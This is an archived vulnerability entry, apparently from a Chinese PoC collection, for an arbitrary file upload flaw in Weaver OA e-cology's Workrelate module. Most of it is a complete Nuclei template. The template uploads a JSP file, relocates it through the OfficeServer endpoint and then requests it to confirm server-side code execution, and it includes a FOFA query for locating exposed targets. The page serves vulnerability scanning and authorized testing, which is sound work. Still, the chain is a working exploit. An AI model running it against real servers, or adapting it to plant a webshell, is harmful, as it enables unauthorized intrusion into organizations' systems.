---
title: 'weaver-uploadoperation-file-upload: Weaver OA Workrelate - Arbitary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver OA Workrelate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-uploadoperation-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/Mq6Zt0qXUbcOYUxUNKlTOArP0PIyELm8dm556AfHP-F9hRgcEDdqdzUNO0R136yc3Yp7xMYfIcmrd9zbqju-i0-6SpySE5rTed7sJqI6NBbwaALHCP9MqGr6eQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-uploadoperation-file-upload.yaml
- https://zone.ci/aliyun/ali_highrisk/306042.html
- https://www.hackjie.com/docs/3325.html
- https://github.com/myh0st/scripts/blob/master/weaver-uploadoperation-file-upload.py
- https://github.com/SleepingBag945/dddd/releases
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-weaver.common.Ctrl-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/maverickpig/article/details/117290372
- https://greynoise.io/resources/noiseletter-february-2026
---

# weaver-uploadoperation-file-upload: Weaver OA Workrelate - Arbitary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Mq6Zt0qXUbcOYUxUNKlTOArP0PIyELm8dm556AfHP-F9hRgcEDdqdzUNO0R136yc3Yp7xMYfIcmrd9zbqju-i0-6SpySE5rTed7sJqI6NBbwaALHCP9MqGr6eQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver OA Workrelate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology contains an arbitrary file upload vulnerability. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: weaver-uploadoperation-file-upload

info:
  name: Weaver OA Workrelate - Arbitary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Ecology contains an arbitrary file upload vulnerability. An attacker can upload arbitrary files to the server, which in turn can be used to make the application execute file content as code, As a result, an attacker can possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/weaver-oa-workrelate-file-upload.yaml
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-94,CWE-434
  metadata:
    max-request: 3
    fofa-query: app="泛微-协同办公OA"
    product: e-cology
    vendor: weaver
  tags: ecology,fileupload,intrusive,vuln

variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "{{randstr}}"

http:
  - raw:
      - |
        POST /workrelate/plan/util/uploaderOperate.jsp HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryVdb2RRl25PuaGhWj
        Accept-Encoding: gzip

        ------WebKitFormBoundaryVdb2RRl25PuaGhWj
        Content-Disposition: form-data; name="secId"

        1
        ------WebKitFormBoundaryVdb2RRl25PuaGhWj
        Content-Disposition: form-data; name="Filedata"; filename="{{filename}}.jsp"

        <%out.println("{{string}}");%>
        ------WebKitFormBoundaryVdb2RRl25PuaGhWj
        Content-Disposition: form-data; name="plandetailid"

        1
        ------WebKitFormBoundaryVdb2RRl25PuaGhWj--
      - |
        POST /OfficeServer HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryVdb2RRl25PuaGhWj
        Accept-Encoding: gzip

        ------WebKitFormBoundaryVdb2RRl25PuaGhWj
        Content-Disposition: form-data; name="aaa"

        {"OPTION":"INSERTIMAGE","isInsertImageNew":"1","imagefileid4pic":"{{fileid}}"}
        ------WebKitFormBoundaryVdb2RRl25PuaGhWj--
      - |
        GET /{{filename}}.jsp HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: fileid
        internal: true
        group: 1
        regex:
          - "&fileid=(.*?)\\'>"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains(body_1,'workrelate/plan/util/ViewDoc')"
          - "status_code_2 == 200 && contains(body_2, 'println')"
          - "status_code_3 == 200 && contains(body_3,'{{string}}')"
        condition: and
# digest: 490a0046304402200f9de6852759a67370506c239d1ed081cc4b5a28d302cee398c0b1256f2e71e402207b23a87fe31ea03add685f1f74af0911e5af1a757f60db214d3d3c99f998487c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-uploadoperation-file-upload-weaver-oa-workrelate-arbitary-file-upload.yaml`](../../pocs/2025/2025_weaver-uploadoperation-file-upload-weaver-oa-workrelate-arbitary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-uploadoperation-file-upload.yaml
- https://zone.ci/aliyun/ali_highrisk/306042.html
- https://www.hackjie.com/docs/3325.html
- https://github.com/myh0st/scripts/blob/master/weaver-uploadoperation-file-upload.py
- https://github.com/SleepingBag945/dddd/releases
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34397
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-weaver.common.Ctrl-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/maverickpig/article/details/117290372
- https://greynoise.io/resources/noiseletter-february-2026
